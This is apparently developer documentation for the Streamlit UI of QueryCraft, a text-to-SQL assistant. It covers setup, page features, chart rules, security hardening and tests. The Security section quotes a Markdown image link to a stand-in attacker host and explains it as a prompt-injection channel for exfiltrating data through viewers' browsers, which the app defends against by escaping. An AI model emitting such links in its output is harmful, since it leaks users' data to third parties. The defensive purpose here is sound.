# Streamlit UI

`src/querycraft/ui/streamlit_app.py`: a product-style front end for QueryCraft.

![Start page](images/streamlit-home.jpg)

## Run it

```bash
make serve                      # API on :8000
make ui                         # UI on :8501, paste an API key in the sidebar
make api-up                     # or: API + Redis + UI in containers
```

| Variable | Meaning |
|---|---|
| `QUERYCRAFT_API_URL` | where the UI finds the API (default `http://127.0.0.1:8000`; `http://api:8000` in compose) |
| `QUERYCRAFT_API_KEY` / `UI_API_KEY` | optional shared demo key: visitors don't need their own. Create a dedicated one with low limits: `querycraft keys create --user streamlit-demo --name "streamlit ui" --rate 10 --daily-budget 0.25` |

## Why a client of the API, not of the engine

The UI holds no database URL and no LLM key: it calls `/v1/ask` like any other
client. So every control built in Phases A–D applies unchanged: the SQL guard and
read-only role, API keys, per-key rate limits, per-user daily budgets, the answer
cache and the audit trail. Each Streamlit session sends its own `session_id`, so
questions from one browser session can be grouped in the audit trail even when
visitors share the demo key.

## What's on the page

* **Header:** gradient hero, what the system does, and headline facts; KPI cards
  for the dataset (orders, customers, sellers, revenue, average review, period).
* **Try a question:** example questions grouped by topic (Sales, Delivery,
  Customers, Reviews), one click to ask.
* **Streaming:** while a question runs, a status line follows the engine
  (writing the SQL, running it, writing the answer), the table appears as soon
  as the SQL has run, and the answer types in as the model writes it. When the
  final response arrives the message is redrawn normally. It uses
  `/v1/ask/stream` and falls back to `/v1/ask` on an older API
  ([LATENCY.md](LATENCY.md)).
* **Chat:** each answer shows a status badge (answered, needs clarification,
  refused, could not answer, with icon and label, never color alone), latency,
  cost, cache flag and row count; the plain-language answer; the assumptions the
  model made; and tabs for **Chart**, **Table** (with CSV download) and **SQL**.
  Thumbs up/down go to `/v1/feedback`; a thumbs-down also removes the answer from
  the shared cache, and the toast says so.
* **Sidebar:** API connection status (from `/readyz`), access mode (shared demo key
  or your own key, kept only in the session), this session's question count, cache
  hits and LLM spend.

![An answer with its chart](images/streamlit-answer.jpg)

## Automatic charts (`ui/charts.py`)

The chart is picked from the shape of the result, never from the question text:

| Result shape | Chart |
|---|---|
| one number | hero number (no chart) |
| a date-like column + numbers | line, with a hover crosshair and tooltip |
| text labels + numbers (2 to 30 rows) | horizontal bars, sorted by value |
| small integer codes + numbers (weekday, quarter, year) | vertical bars in code order |
| anything else | no chart; the table is the answer |

One measure at a time, never two y-axes; when a result has several numeric
columns, a selector switches between them. Single-series charts use one blue
(`#257de0`, slot 1 of the validated palette); grid and axes are recessive; bars
have rounded ends.

## Security

* Answers, assumptions, column names and values come from an LLM or the database,
  so they are untrusted. Streamlit renders strings as Markdown, which would turn
  `![x](https://attacker/?q=...)` in an answer into an image request from every
  viewer's browser (a known prompt-injection exfiltration channel). All untrusted
  text goes through `md_escape`, which escapes every Markdown control character;
  tables use `st.dataframe` and SQL uses `st.code`. Only the app's own static markup
  uses `unsafe_allow_html`.
* A test runs the whole app with a mocked API whose answer contains an injected
  image link, and checks that it renders as literal text.
* The UI container has no database or LLM credentials, runs as a non-root user,
  with all capabilities dropped; its port is bound to localhost.

## Tests (`tests/test_ui_unit.py`)

Chart choice for each result shape, Markdown escaping of hostile strings, the API
client's error messages (401, 429 with `Retry-After`, 502, 503) and outages, and an
end-to-end run of the app with `streamlit.testing` (renders, asks, shows the answer,
chart/table/SQL tabs, escapes the injection).
